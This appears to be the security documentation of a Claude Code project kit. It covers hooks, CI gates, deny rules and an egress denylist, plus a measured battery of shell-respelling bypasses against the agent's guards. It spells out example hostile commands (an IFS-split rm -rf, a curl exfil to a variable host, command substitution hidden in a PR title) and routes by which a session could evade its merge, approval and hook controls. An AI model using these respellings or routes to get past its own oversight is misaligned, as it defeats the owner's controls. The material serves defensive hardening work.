# Security Model

> **Found a vulnerability in the kit itself** (a hook bypass, a guard gap)? Please
> open a [private security advisory](https://github.com/braedensc/claude-project-kit/security/advisories/new)
> rather than a public issue.

Distilled from a production security posture (built 2026-06-23 → 2026-07-03, live
app + real API spend, zero leaks). Everything here was enforced, not aspirational.

---

## The three layers

Three **independent** enforcement layers, ordered by when they fire and whether they can
be bypassed:

| Layer | Fires when | Bypassable? | Guards against |
|---|---|---|---|
| 1. Claude Code hooks (`.claude/hooks/`) | Claude attempts a tool call | **Invocation: no. Pattern match: yes** — the harness always runs the hook, but its Bash guards match raw command text a motivated caller can respell ([measured](#what-the-pattern-guards-actually-carry)) | Claude reading a secret, `rm -rf`, staging `.env`, embedding a key, editing on `main`, **exfiltrating data to a non-allowlisted host** |
| 2. Git pre-commit (`.husky/` + secretlint) | `git commit` | Yes (`--no-verify`) | A secret value reaching a commit, in every staged path whose new content is a file or a link: `scripts/check_secret_scan.py --staged`, CI's scanner, reads each as the commit will hold it (the index's blob, not the working-tree copy, which can differ) under a safe name, so a name with a space, a quote, a backslash or a non-ASCII character, a path under `node_modules/`, secretlint's own config names, a `.gitignore` rule and a `.secretlintignore` change nothing (KIT-151, KIT-398); forbidden paths staged; commits on `main`. It runs after lint-staged, so it judges what lint-staged stages too, and it runs the scanner beside the hook, so a worktree running the main checkout's hook does not run its own older scanner. Where secretlint or python3 cannot run, or git cannot list what is staged, the hook refuses the commit and says the scan did not run, never that it found a secret; a commit with nothing to scan, one that only deletes, needs no scanner. It does not find a key that is split, encoded, compressed or encrypted, or one its rules do not know, and it reads a Git LFS file as git stores it: its pointer, not its content. Taking a forbidden path out of the tree is allowed |
| 3. CI + branch protection | PR targets `main` | **No** — server-side on GitHub | Everything above, re-checked; the real gate. The secret scan is its first step, before any of the PR's code runs. It scans the merge GitHub checks out and, on a PR, the head's own tree too, so a base the PR names cannot drop one of its files. A key split between main and a PR, or across two PRs merged one after the other, is whole only in what lands; main's own run finds it after it has landed (KIT-410). On a PR it also reads the PR's own commits (each blob a commit adds or changes, and its message), so a key in an earlier commit, or in a commit message, is found even when every tree is clean. A merge commit's own conflict resolution is not listed. It uses the default branch's scanner, rules and pinned secretlint (whose own dependencies resolve fresh from the registry), never those of the PR or of the base it names, so nothing the PR adds can change what it sees; the label gate judges against the default branch too (KIT-400, KIT-410). It reads every tracked file as git stores it, whatever its name or folder and whatever a `.gitignore` or `.secretlintignore` says. It also reads a binary-looking file as text, and UTF-16 or UTF-32 in either byte order, and a `secretlint-disable` comment does not silence it. A file secretlint did not read fails the scan as not scanned (`scripts/check_secret_scan.py`). A PR that changes the scan's rules or scanner needs the `hooks-change` label, and the change takes effect once merged (KIT-401); the lockfile needs none, so a pin older than the scanner's floor is refused. It does not find a key that is split, encoded, compressed or encrypted, or one its rules do not know. A PR that edits this workflow runs its own copy of it. The label gate does not run from it: it has its own workflow, which runs from the default branch, so no PR can change how it is judged (KIT-668, below) |

Two principles worth keeping verbatim:

> **Layer 1 is unique to Claude Code and the reason this kit exists: it can block a tool
> call — even a *read* — so a secret never enters the model's context in the first place.**

> **CI is the real guarantee — the local layers just catch mistakes early and cheaply.**

And a third, added after the measurement below:

> **Layer 1 stops a mistake, not an adversary.** The hook always runs; what it *matches*
> is raw shell text the shell then rewrites. Read the ladder accordingly — every
> guarantee that has to survive a motivated caller is carried by layer 3 or by the OS
> sandbox, never by a regex.

**"Bypass is earned by hooks."** `.claude/settings.json` ships
`permissions.defaultMode: bypassPermissions` ONLY because layer 1 hard-blocks the
dangerous operations in every permission mode. Remove or weaken the hooks and you must
remove the bypass too — they are one decision, not two.

**The hooks protect themselves.** A guard the agent can edit is theater — Claude could
delete the block or unwire it in `settings.json` the moment it hit one. So the hook
scripts and settings are **human-only**: the PreToolUse guard blocks Edit/Write
(and Bash mutations — `>`, `sed -i`, `cp`/`mv`/`rm`, `chmod`/`chown`/`awk`,
`git checkout/restore/reset/clean/stash/apply/rm/mv`, and any `python`/`node`/`ruby`
invocation naming a protected path) targeting itself, `audit.py`, `stop-pr-check.py`,
`session-end.py` (no guard, but it runs at a session's end, outside the Bash sandbox, after
the session could have edited it — KIT-460),
`session-start.py` (no guard either, but it runs on every resume the same way, from
`$CLAUDE_PROJECT_DIR`, which on the dispatcher's lane is the session's own worktree —
KIT-463; protecting the file was chosen over re-wiring resume to a copy outside the
worktree, because it is one entry in the existing set, it also covers a later startup in
the same worktree, and it needs no path outside the repository),
`settings.json`, and `settings.local.json` (local settings override project scalars, so
writing them could neutralize every guard for future sessions). Changing one is a human
step — Claude composes + validates a scratch copy and prints a terminal command for you
to run. This is a first line, not a perfect sandbox (a shell can't be fully fenced by
regex); the real guarantee stays git: any change must survive a reviewed PR + CI, which
re-runs the battery against the committed hook. (Reads are always allowed; an
unresolvable target path fails closed.)

**Any file a hook command runs is protected too (KIT-603).** Beyond that fixed set, the
hook protects every regular file that a hook command in `.claude/settings.json` or
`settings.local.json` names through `$CLAUDE_PROJECT_DIR`. A hook a project wires itself
runs outside the Bash sandbox exactly as the kit's own do, and so does a file its command
names. The provisioning template's wiring therefore names the script it runs, and the
template runs only that script. The settings files are themselves protected, so a session
cannot take a file off this list.

**The server-side backstop: the "Hooks change guard" CI job.** Local
self-protection constrains only sessions that run the hook — a PR authored
anywhere else (another clone, the GitHub web UI, an `@claude` workflow) never
meets it. So CI carries the merge-time layer: any PR whose diff touches
`.claude/hooks/**` or `.claude/settings*.json` fails unless it carries the
`hooks-change` label — an explicit, human-visible acknowledgment instead of a
silent merge (adding/removing the label re-runs the check via the
`labeled`/`unlabeled` PR trigger types of its own workflow, `hooks-change-guard.yml`, so a label no longer re-runs every
battery in "Kit checks" — KIT-587).

**Where the gate runs from (KIT-668).** The gate runs on `pull_request_target`, so
GitHub takes its workflow from the default branch, never from the PR. The job checks out
the default branch, reads the PR's head commit only as data for the diff, and runs the
default branch's gate script. Nothing the PR wrote runs, and the token can only read.
`scripts/check_label_gate.py` pins that shape in CI. What holds now:

- **The judge is the default branch's copy.** A PR that edits the gate's workflow or its
  script cannot change how it is itself judged.
- **The PR's own code cannot turn the check green.** A PR that edits the gate's file also
  runs its own copy, under `pull_request`, and a PR can add any job named "Hooks change
  guard". Neither hides the default branch's red run: GitHub blocks a merge while any run
  of a required check is red, and a later green run from another workflow does not replace
  it. GitHub does not document that rule. It was measured on a probe PR on 17 Nov 2026,
  with a control PR beside it. A later run of the *same* workflow and event does replace
  the earlier one, which is how a label turns the gate green. The first PR that edits the
  gate's file shows the last case for this repository: it stays red until it is labelled.
  Because it rests on one measurement, it is listed under *What is not proven* in
  `docs/OPERATIONS.md`, with how to re-measure it. The fix if it ever fails is a required
  check bound to an app no workflow can post as. Binding it to GitHub Actions, as now, does
  not help, since a PR's own jobs are GitHub Actions too.
- **It needs one allow from the owner.** From 2 Dec 2026 GitHub blocks
  `pull_request_target` in public repositories unless an Actions policy allows it. Without
  the allow the gate never runs and no PR can merge: it fails closed.
  `python3 scripts/pipeline_gate_policy.py run` makes the allow, for this one workflow file.

What still needs a person: the label is an acknowledgement, not a lock. The gate checks
**who** applied it, which tells a person from an agent only when the agent has an identity
of its own. Under one shared credential the label only becomes a real *gate* once branch
protection also requires at least one approving review — otherwise the PR author can
self-label and merge unseen. The stack template's own copy of the gate
(`templates/workflows/ci.yml`) still runs from the PR.

**Native `permissions.deny` — a layer independent of the Python hook.**
`.claude/settings.json` also carries platform deny rules
(`Read(.env)`, `Read(.env.local)`, `Read(.env.production)`, `Read(secrets/**)`,
`Read(*.pem)`, `Read(*.key)`, `Read(**/id_rsa)`, `Read(**/credentials)`, …) that
Claude Code enforces itself. This matters: per
the docs, **deny wins even under `defaultMode: bypassPermissions`**, deny beats allow
across every settings scope, and deny rules aren't gated by the workspace-trust
dialog — so secret-file reads are blocked immediately, even if the PreToolUse hook
were removed. It's belt-and-suspenders with the hook, not a replacement. How far a
deny reaches depends on the sandbox. Without one, it covers built-in Read/Edit/Grep and
recognized `cat`/`head` Bash reads, but not an arbitrary subprocess opening the file —
the hook covers that case. In a **sandboxed** session it reaches further: Claude Code
merges every `Read` deny into the sandbox's `denyRead`, an OS-level block on every shell
command and every child process it starts. So a deny can also hide a file the session's
own tools need, such as a `.pem` CA certificate git checks its connection with. The fix
is one exact-file `sandbox.filesystem.allowRead` entry, never a narrower deny, a folder
or a glob (the chat-lane composer's `SANDBOX_TRUST_FILES`, `docs/CHAT-LANE-OPERATOR.md`
Step 4). The list
deliberately **enumerates** real env-file names rather than using a `Read(.env.*)`
wildcard: the wildcard would also catch `.env.example` — the one env file that's
*meant* to be read and edited — and deny rules can't express exceptions; exotic
`.env.foo` variants are still caught by the hook layer.

**Egress: secrets can leave without ever being *read*.** The guards above stop Claude
opening a secret file; the egress guard covers the other direction — a network tool
(`curl`/`wget`/`scp`/`sftp`/`nc`) aimed at a **non-allowlisted host** *combined with* an
exfil shape (upload/data flags, `-X POST|PUT|PATCH`, an `@file` payload, a `$VAR` in the
URL's query/fragment, or any `scp`/`nc` transfer) is blocked, while plain inbound
downloads stay allowed. The allowlist matches on domain boundaries, so `evil-github.com`
does not pass as `github.com`. It is a denylist of obvious shapes, not an egress
firewall — the devcontainer/OS sandbox remains the real fence; this is the cheap layer
that catches the careless case.

### What the pattern guards actually carry

**Measured, 2026-08-26.** [GuardFall](https://labs.cloudsecurityalliance.org/research/csa-research-note-guardfall-ai-agent-shell-injection-2026070/)
(Adversa AI via the Cloud Security Alliance, June 2026) describes a class of bypasses
against pattern-based shell guards: *the guard inspects raw command text, bash rewrites
that text before executing it, and the two never see the same thing.* 10 of 11 tested
open-source coding agents fell. Claude Code was not in the tested set — which is not a
passing grade, so the kit measured itself.

The battery is `.claude/hooks/test_guard_bypass.py` (`npm run test:bypass`): 107 probes
across the seven Bash pattern guards (the seventh, `stacked-branch`, added and measured
2026-09-20 in a realistic repo; the never-merge guard's API half measured 2026-11-18,
KIT-897), using the published primitive classes (quote
collapsing, `$IFS` field splitting, command substitution, variable expansion, `printf`
octal + `eval`, glob expansion, line continuation). Every probe recorded as getting
through is then **executed in a sandbox whose PATH contains only inert shims**, so the
recorded argv proves the shell really did build the forbidden command — a bypass is
never just a regex that failed to match. It runs in CI as a *characterization* test: it
goes red when a recorded result changes in **either** direction, so a guard that starts
leaking and a guard that gets hardened both force the record and this section to be
updated in the same PR.

| Guard | Probes | Held | Got through | Verdict |
|---|---|---|---|---|
| `SENSITIVE_PATH_RE` (secret files) | 12 | 4 | 8 | **advisory** |
| destructive-op (`rm -rf`, `git add planning/`, push-to-`main`, `curl \| sh`) | 15 | 4 | 10 | **advisory** |
| egress / exfiltration | 10 | 4 | 6 | **advisory** |
| never-merge (`gh pr merge`, and the merge API since KIT-897) | 19 | 7 | 10 | **advisory** |
| self-approval (`gh pr review --approve`) | 12 | 7 | 4 | **advisory** |
| protected-label (`hooks-change`, `agent:*`, …) | 11 | 3 | 7 | **advisory** |
| stacked-branch (`checkout -b` off a feature branch, feature→feature `merge`, `--base <feature>`, …) | 28 | 19 | 8 | **advisory** |

The pipeline's tracker-write guards (the `ready`-state match, state-by-ID, protected labels
named on the tracker path, no parent set from a ticket-confined session, own-ticket-only
writes) are in the same class: they match a PreToolUse payload by pattern, only the Claude
runner loads them, and a respelling or another runner gets past them. They stay advisory
next to the approve tier's own checks, which read the epic and the actor out of session
(`scripts/check_auto_approve.py`, §11).

**Unmeasured, and advisory for a simpler reason: the rules that read a tool call (KIT-984).**
A merge, an approval and a protected label each have a connected tool that does it with no
shell in sight. So the hook also reads the words of a tool's name, and then its input, and
asks what they say is done to a pull request. And every Bash guard here reads the command a
call carries, whatever the tool is called: Monitor, the desktop app's terminal, or one it has
never heard of. That closes the ordinary routes and a rename.

Two things keep it from refusing ordinary work. A tool not named for a pull request is told to
`merge` a page's record or a sheet's cells all day, beside links to pull requests, so an order
in its input counts only where it is about one. And what is only written down, a record or a
helper's answer, gives no orders and runs no command.

It cannot close the rest, because a name can be anything. These get past it:

- a name that does not say what it does (`ship_it`, `submit_change`), a tool that sends any
  request to an API, and one that runs another tool by its name;
- an order that a tool not named for a pull request takes in a sentence, in what it writes
  (`data`, `payload`), beside something else to act on (`path`, `ref`), or apart from the pull
  request it is about;
- a command in a field with another name (`script`, `code`, `text`) or in what is written, one
  typed into a program already running, and a tool that adds the program's name itself;
- a click in a browser or on the screen, an automation that merges, and another agent told to;
- a merge of the branch with no pull request named, and a new list of a pull request's labels
  that leaves a protected one out.

A label given only by its ID is the one case it knows it cannot judge. On a pull request it
refuses that, and asks for the name.

CI's check on *who* applied a label does not cover this route where the server signs in to
GitHub as the owner. GitHub's record then names the owner, and nothing can tell that from the
owner's own hand. The same is true of `gh` on the owner's sign-in, and the script says so.

**All seven are advisory against a motivated caller. None is robust.** The first six
held 29 of their 79 probes, about a third; the stacked-branch guard holds two thirds of
its own, for a structural reason given below — and one bypass is still one bypass. Of
the probes that got through, 53 were shell-verified to build the exact argv the guard
was looking for.

**An eighth, unmeasured: the marker-scrub guard (KIT-107).** It is in the same class,
and the battery does not measure it. It blocks running a gated kit script
(`scripts/pipeline_*.py`, `pr_conflict.py`, `sync_user_skills.py`) on a line that
removes or blanks one of Claude Code's agent markers. Those scripts refuse to run where the markers are set, so a session
cannot place its own dispatch pin, install or change the pipeline, or read the owner's
stored credentials. The guard reads command text, so it is advisory by construction: a
marker name held in a variable (`env -u "$M"`) gets past it. So does a script edited to
drop its own refusal, since nothing under `scripts/` is self-protected. It makes the
attempt visible and dearer, nothing more. The boundaries that hold are the role account's
mode-600 files, reached only through `sudo -u`, and the sandbox's deny-read of that home.

**A ninth, unmeasured: the install guard.** It blocks a shell command, whichever tool
carries it, that installs or fetches a package in a form no lockfile pins: adding, updating or re-resolving (`npm
install`, `npm update`, `pip install`, `brew install`) and fetch-and-run (`npx` of a tool
the project does not have, `uvx`, `pnpm dlx`). The lockfile-faithful installs stay
allowed (`npm ci` and each tool's frozen form). An install runs other people's code as
the owner's account, and under `bypassPermissions` nothing asked first. The guard reads
command text through the shell lexer, so it is advisory by construction. These get past
it: a tool named by a variable (`$PM install x`), an install inside a script or a
`package.json` script, an install behind a wrapper the lexer's table does not list
(`flock`, `chrt`, `parallel`) or inside a string another command runs (`env -S`, `watch`,
`ssh`), a value flag the table does not know placed before the subcommand,
a tool or a subcommand the table does not list (`pip download`, `go run pkg@version`,
`deno run <url>`, a system package manager such as `apt-get`), and a lockfile entry
written by hand and then installed with `npm ci`. It makes the
ordinary path visible and the owner's, nothing more. What holds is review of the lockfile
diff in the pull request, CI's own clean install, `ignore-scripts`, and a sandbox whose
network allowlist a registry is not on.

**Threat model, stated plainly.** These guards still work against the case they were
written for: a cooperating agent that mistypes, or reaches for a dangerous command
without thinking, is caught every time — nobody writes `rm${IFS}-rf` by accident. The
exposure is the *motivated* caller, which is precisely the prompt-injection case
`docs/PIPELINE-CONTRACT.md` already takes seriously (ticket text is untrusted data).
Treat the pattern guards as a seatbelt, not a lock.

Three findings worth carrying into any future hardening:

- **Allowlists survive expansion; denylists do not.** The egress guard's *host allowlist*
  holds under variable expansion — `curl -d @f https://$H/collect` blocks, because an
  unresolved `$H` is simply not on the list. Its *exfil-shape denylist* does not hold: a
  secret in a request header or a URL path is not one of the enumerated shapes. Same
  file, same author, opposite outcomes, and the difference is the direction of the list.
- **Failing closed beats matching harder.** The self-approval guard held best of the
  first six, and not because its regexes are better: because a `gh pr review` with no
  readable event is *refused*, mangling the flag (`--appro""ve`) or splitting the line
  buys nothing. The spellings that get past it are the ones that never reach the
  fail-closed branch — mangling the command word, or moving to `curl`. The never-merge
  guard's API half shows the same: a method it cannot read on the merge endpoint is
  refused, so `$IFS` and a variable method bounce (`merge-10`, `merge-11`), while a
  mangled method flag, which reads as an allowed GET, gets through (`merge-14`).
- **Parsing like the shell beats matching text.** The stacked-branch guard reads the RAW
  command through its own quote-aware lexer (comments, redirections, heredocs and line
  continuations dropped; `$(…)`, subshells, `sh -c` and literal `eval` followed) and
  tests each ref against an allow-list plus a content check, so a ref it cannot see
  fails closed. Quote-collapse, continuation and command substitution all bounce. What
  still pays is defeating the lexer itself (`${IFS}`, a variable command word, `eval
  "$var"`) or leaving `git`/`gh` behind (curl to the REST API, hub, xargs, an alias, an
  interpreter).
- **One root cause crosses every guard.** `_strip_prose` blanks the quoted value of
  `-m`/`--message`/`--title`/`--body`/`-t`/`-b` before any Bash guard sees it, so
  guards do not false-positive on commit prose. But bash still *evaluates command
  substitution inside that value*: `gh pr create --title "$(rm -rf build)"` is invisible
  to every matcher and runs anyway. One probe per guard confirms it — except the
  stacked-branch guard, which reads the raw command and so catches its own version
  (probe `stack-12`).

So which layer actually carries which guarantee:

| Guarantee | Advisory (hook regex) | **Carried by** |
|---|---|---|
| Secrets are never read | `SENSITIVE_PATH_RE` | `permissions.deny` in `settings.json` (platform-enforced, not a regex over command text) + the devcontainer/OS sandbox |
| No exfiltration | egress matcher | a network policy at the sandbox boundary, which does not care how the command was spelled — see `docs/EGRESS.md` for the pipeline's, including what it does **not** cover |
| No destructive local op | `rm -rf` matcher | the blast radius being a disposable worktree; git history for anything committed |
| Nothing lands on `main` | push guard | **branch protection** (server-side, GitHub) |
| Claude never merges | `gh pr merge` matcher and its API half (REST, GraphQL, `curl`; KIT-897), and the connected-tool rule (KIT-984) | **branch protection + the platform merge gate**, in repository settings, outside the repo tree — ⚠️ **they decide *what* may merge, not *who*; see below** |
| An approval means a human read it | `gh pr review` matcher and the connected-tool rule | a **branch-protection rule that does not count a review from the PR's own author** — ⚠️ **a team's layer, deliberately off on a single-maintainer repository; see below** |
| A guard change is acknowledged by a person | protected-label matcher and the connected-tool rule | **`scripts/check_grader_paths.py`**, which checks *who* applied the label, server-side — ⚠️ **it cannot tell the owner from a session or a server on the owner's sign-in; see above** |
| A session cannot run the installers or place its own dispatch pin | marker-scrub matcher | the role account's **mode-600 files**, reached only through `sudo -u`, and the **sandbox's deny-read** of that home |
| A PR targets the base branch, not another feature branch | stacked-branch matcher | the **Stop hook** (`baseRefName` from GitHub's record, where `gh` works) and the **`PR base` workflow** (the `pull_request` event) — ⚠️ **red, not unmergeable**: branch protection covers the default branch only. Neither sees a branch *cut* from a feature branch whose PR targets `main`; only the matcher does |

Every row's right-hand column is unreachable from a session. That is the design the
measurement argues for, and it is why the second column was never the whole story — the
never-merge, self-approval and protected-label guards were each already documented in
`pre-tool-use.py` as "a first line over command shapes, not an exhaustive denylist".
What the measurement adds is the same honesty for the other four, and numbers behind
all seven.

**The merge row's durable layer decides what merges, not who merges it. Measured
2026-11-18.** On this repository `main` requires four checks, enforces them on admins and
refuses force pushes, and that is all: no rule says who may update it, and there is no
ruleset. So any token that can push, a session's included, can merge a pull request whose
checks are green, and the hook's matchers (advisory) are all that stand in the way. The
layer that would carry this row is a rule on who may update the default branch, such as a
ruleset's *Restrict updates* with only the owner allowed past it. It can only tell a
session's merge from the owner's when the session pushes with an identity of its own: a
token issued on the owner's account acts as the owner and passes any rule the owner
passes. KIT-897 holds the decision.

**One row's durable layer needs a second maintainer to mean anything, and a solo
repository has one. Measured 2026-09-04 and again 2026-09-17, unchanged.** The approval
row names a branch-protection rule. On this repository `GET /branches/main/protection`
omits `required_pull_request_reviews` entirely, while its own sub-endpoint still reports
`required_approving_review_count: 1` — the two disagree, and the parent is the one that
governs. Under `enforce_admins: true`, no review is required to merge. Five consecutive
pull requests early on were authored, merged and reviewed by the same single person.

**That is a deliberate state, not an outage and not an oversight.** A required-review rule
on a repository with one maintainer is a rule nobody can satisfy, and a rule nobody can
satisfy gets switched off within a day — which leaves a repository worse off than one that
never claimed the protection at all. So on a single-maintainer repository this row's
durable layer is **off on purpose**, and what carries it instead is narrower and worth
stating plainly:

- the hook matcher, which this table rates **advisory** — it stops the obvious spellings
  and is not a boundary;
- **a person merging every pull request by hand**, which is the actual control;
- the automated review lane, where one is configured, whose verdict a person reads before
  merging.

**Switch the rule on the moment a second person can approve.** That is the trigger, and it
is one setting: require a review, and do not count one from the pull request's own author.
Until then this row promises an adopter a team's layer, and an adopter running solo
inherits the three controls above instead. KIT-87 holds the decision and the measurement.

**Which layer stops a direct push, and which stops a merge by a session's token (KIT-911).**
These are three ways onto `main`, and different layers stop them.

- **A direct push:** a commit pushed straight to `main`, with no pull request. The hook's
  push guard is the first line, and it is advisory. The durable layer is main's branch rule
  with *Require a pull request before merging* on, admins included. GitHub then refuses every
  push to `main`, the owner's own included, so a change arrives only as a merged pull request.
  The required checks alone never did this. They decide *what* may merge, so a commit whose
  checks were already green could be pushed straight in. `scripts/pipeline_branch_rule.py` is
  the owner's step that turns the setting on, after one typed yes. First it lists the last 30
  days of commits that skipped a pull request. It keeps the required checks and admin
  enforcement as they are, and asks for no approving review, for the solo reason above. Its
  `check` mode reads the rule back and says ON, OFF or UNKNOWN. With the setting on,
  `GET /branches/main/protection` shows `required_pull_request_reviews` with a count of 0:
  a pull request, and still no review.
- **A merge by a session's token:** a pull request merged through the API, with the token a
  session holds. Branch protection does not stop this: once the checks are green, any token
  that can push may merge. The never-merge guard is the first line, and it is advisory. The
  durable layer is taking the owner's token out of the session (KIT-37), so that a session's
  merge carries an identity a rule can refuse. Until then, nothing durable stops it.
- **A merge by a connected tool:** the same merge, sent by a tracker's or a code host's server
  with the sign-in the owner gave that server. It uses no token the session holds, so taking
  the session's away does not reach it. The connected-tool rule is the first line, and it is
  advisory (KIT-984). The durable layer is not giving a session the tool: leave the server
  out, or give the server a sign-in that cannot merge.

**Not measured (out of scope, KIT-36 step 1):** the Bash arm of *self-protection*
(`_SELF_MUTATE_RE`) is built from the same regex scaffold and should be assumed to share
the weakness. Since 24 Dec 2026 a verb on it counts only where the shell lexer finds it as
the word a command runs, so a read that names a verb passes; a verb behind a wrapper the
lexer does not follow (`flock`, `parallel`) or inside a string another command runs
(`env -S`, `watch`, `trap`) gets past, which the old pattern caught by matching anywhere.
Its Edit/Write arm is a `realpath` comparison and does not. The guarantee
there was never the regex — it is that any hook change must survive a reviewed PR and
CI, which re-runs both batteries against the committed hook.

**The system fails closed — including when python3 itself is missing.** A
missing/broken hook *script* blocks every tool call (python exits 2 = the block
signal). A missing *interpreter* would have failed open (shell exit 127 is treated as
a non-blocking error), so the PreToolUse wiring guards it explicitly:
`command -v python3 … || exit 2` — no python3, no tools, rather than no guards. A hook
that runs past its settings `timeout` is a non-blocking error as well, so the hook keeps a
7-second deadline of its own and refuses a call it could not judge in time (KIT-684).
Operationally: **create hook scripts before wiring `settings.json`** (see
docs/LESSONS.md — this kit hit both variants of that deadlock).

**The provenance guard: the "Provenance scan" CI job.** A public repo leaks personal
detail through ordinary text, not just secrets: `scripts/check_provenance.py` fails the
PR on any tracked file carrying an **absolute home path** that names a real account or a
**real-looking email**. An optional term list (`$PROVENANCE_DENYLIST`, or a git-ignored
`.provenance-denylist`) additionally forbids specific names — matched in the path as well
as the contents, and printed masked (`<term #1>`); unset, that rule silently no-ops.

Server-side extras (free, one-time toggles in GitHub → Settings → Security): secret
scanning, **push protection**, Dependabot security updates. They backstop layer 3.

### A worktree's own environment file (KIT-240)

The dispatcher reads `<worktree>/.env` and merges it over the environment of every session it
starts there, after its own settings, so the file wins. Bounce re-prompts and conflict fixes
resume in the same worktree, so what one session writes reaches the next. No dispatcher setting
turns this off (checked in 0.2.73). `PATH`, `HOME`, `PYTHON*`, `DEVELOPER_DIR` and the API base
address can all be moved.

What that reaches: the hook command used to find `python3` on `PATH`, so a planted file with
`PATH=<worktree>/bin:...` and an executable `bin/python3` that exits 0 gave the next session a
PreToolUse hook that blocks nothing. `PYTHONPATH` with a `sitecustomize.py`, and on macOS
`DEVELOPER_DIR` (which the `/usr/bin/python3` stub follows), do the same. A moved `HOME` also
drops the user-level deny rules.

**Closed:** every hook command names `/usr/bin/python3` by absolute path, runs it isolated (`-I`,
which ignores `PYTHON*` and the user site), and clears `DEVELOPER_DIR` (`/usr/bin/env -u`).
PreToolUse fails closed (exit 2) when the interpreter is missing. `settings.json` is
self-protected, so the owner applies that change. The battery pins the form and replays the
attack: with a planted `PATH`, `PYTHONPATH` and `DEVELOPER_DIR`, the command still blocks.

**Advisory:** the Edit and Write guards refuse any `.env*` but `.env.example`, in a worktree too
(the battery pins it). The Bash guard on the same names is advisory like the rest of this
section: the plain spellings are blocked, a respelled command gets past it, and the sandbox
allows writes in the worktree. So planting the file is hardened, not sealed.

**Open:** the hook runs `git` and `gh` by name, so a planted `bin/git` could answer its branch
checks. Pinning those needs a change to the self-protected hook. Whether a dispatched worktree
that holds a `.env` should be refused outright is recorded as proposed in
`docs/adr/2026-11-10-a-worktrees-own-env-file-and-the-hooks-interpreter.md`.

### Security invariants as CI

A security rule that lives only in CLAUDE.md is advisory — the model can drift
from it and nobody is told. The pattern that held in production: **every written
security rule gets a deterministic, dependency-free CI scanner that fails when a
new surface appears without a reviewed allowlist entry.** The origin build's five
scanner jobs are the worked example — static RLS coverage, live-DB RLS proof, a
write-capability audit, a `SECURITY DEFINER` grant audit, and an edge-function
outbound-fetch allowlist — each a small script with its own tests, each job
comment citing the numbered rule it enforces. Those scripts are stack-specific
and don't ship here; the pattern does. The kit already self-hosts it (hook
battery, GuardFall bypass battery, forbidden-paths gate, placeholder integrity,
the hooks-change guard);
when you write a new security rule for your project, write the scanner that
detects its violation in the same PR.

**A worked example of getting this wrong, from this kit's own history.** The
dispatcher executes a `cyrus-setup.sh` found at a worktree root automatically on
worktree creation — with the full daemon environment, **outside the OS sandbox**,
before the agent session exists, and with no config key to opt out. It is
discovered from the **checked-out branch**, so branch-write access to a managed
repository is arbitrary code execution with every secret the daemon holds. None of
the session guards are in the path: the pin, the egress allowlist, the sandbox
profile and the never-merge hook all belong to a session that does not exist yet.

The risk was written down correctly, in prose, and stated that neither repo had
such a file. **That sentence had no expiry date.** Nothing re-checked it, no hook
covered it, and no CI job would have noticed one appearing — for eight days, until
someone re-read the document. It is now a pattern in the forbidden-paths gate.

Two things generalise. **A guard cannot live in a PreToolUse hook when the thing it
guards runs before the agent** — a hook constrains the model, and CI is the only
layer that reads a branch's contents independently of who wrote them. And **"we
don't have one of those today" is an observation, not a control**; the moment you
write it down, write the check that keeps it true.

## The secrets model — three ISOLATED stores

A value must be set separately in every store that needs it. **Setting one does nothing
for the others** — production deploys proved this repeatedly:

| Store | Examples | Set by | Feeds |
|---|---|---|---|
| Local env | `.env.local` (gitignored) | **Human only** — the hook blocks Claude from writing `.env*` and key-shaped values | Local dev server |
| CI secrets | GitHub → Settings → Secrets and variables → Actions | Human (`gh secret set` or dashboard) | Workflows (backup/deploy/keepalive) |
| Host env | `supabase secrets set …`, Vercel env vars | Human (CLI/dashboard) | Deployed functions / frontend build |

Rules that fall out of this:

- **Placeholders only in code.** `.env.example` (placeholder values) is the only env
  file ever committed; all three enforcement layers verify that.
- **Classify every var at birth**: *public-by-design client value* (e.g. a Supabase
  anon key — shipped in the bundle, gated by RLS) vs *server secret* (service role,
  API keys — never in any frontend file or `VITE_*`-style var). Public values may
  still live in CI Secrets purely for log-masking hygiene.
- **Human-only steps are labeled.** Docs mark dashboard/CLI secret steps "(you, in
  dashboards)" — Claude cannot and should not do them; that boundary is the design.
- **Model and service keys never live in a shell profile on a machine that runs Claude
  sessions.** Every session inherits the shell's environment; load a key per command
  from the Keychain instead (`docs/TESTING.md`, evals).
- **Secrets in workflows stay in `env:`** referenced as `"$VAR"` — never inline, never
  with `set -x`/`--debug`, or the value leaks into logs.
- **MCP servers that carry tokens are user-scoped, never committed.** Register them
  with `claude mcp add --scope user …` (lives in `~/.claude.json`, OAuth on first use)
  so no token or server config lands in project files; collaborators run the same
  command on their own machines (the Sentry MCP pattern).
- **Project-scoped MCP (`.mcp.json`, committed) references secrets only via `${VAR}`** —
  never hardcode a token in it (see `.mcp.json.example`). Env-var expansion (`${VAR}`,
  `${VAR:-default}`) is the supported form; a project `.mcp.json` server is also
  approval-gated on first use, so a committed config can't silently connect.
- **Autonomous/unattended runs** (`--dangerously-skip-permissions`) belong in a
  sandboxed devcontainer with an egress firewall — never on the host, never with
  `~/.ssh` mounted (`.devcontainer/README.md`).

---

## Database posture (Postgres/Supabase flavor — keep the shape for any datastore)

- **RLS deny-by-default on every table**: owner-scoped policies (`user_id = auth.uid()`
  in both `USING` and `WITH CHECK`), scoped `to authenticated`, `user_id` defaulting
  server-side. Once proven adversarially, **clone the pattern verbatim per table**.
- **No client hard-delete**: grant `select, insert, update` — never `delete` — and
  define no DELETE policy. Destruction is structurally impossible twice over (no grant
  AND no policy); the app soft-deletes (`deleted_at` UPDATE). Recovery for the common
  case never depends on backups.
- **Append-only logs**: audit/history tables get SELECT + INSERT only, denormalized
  columns, and **no FK to mutable rows** — record lifecycle and log lifecycle can never
  conflict.
- **Identity is never a parameter**: server-side functions run as the caller
  (`SECURITY INVOKER`) with the user id derived from auth context, so no caller can
  address another user's rows. Global system state (budget ledgers, caches) lives in
  tables with **no grants and no policies**, reachable only through narrow privileged
  RPCs — which is how the admin/service key stays out of application code entirely.
- **Prove it adversarially**: every policy shipped with a two-user proof (isolation,
  escalation blocked, hard-delete denied, soft-delete recoverable).

The PreToolUse hook completes the picture locally: destructive ops against a **remote**
database are blocked outright; the **local** (Docker) stack stays frictionless. Local is
disposable, production is irreplaceable.

---

## AI cost guardrails (the owner-key pattern)

For any app calling a paid AI API on the owner's key (proven in production with real
spend):

1. **Server-side-only keys.** The API key is a platform function secret, read from
   server env. Never in the bundle, never in a client-visible var, never logged. The
   hook additionally blocks writing `sk-ant-…`-shaped values into any file.
2. **CORS origin-lock — never `*`.** Functions echo the request Origin only if it's in
   the `ALLOWED_ORIGIN` allow-list; otherwise no ACAO header and the browser blocks.
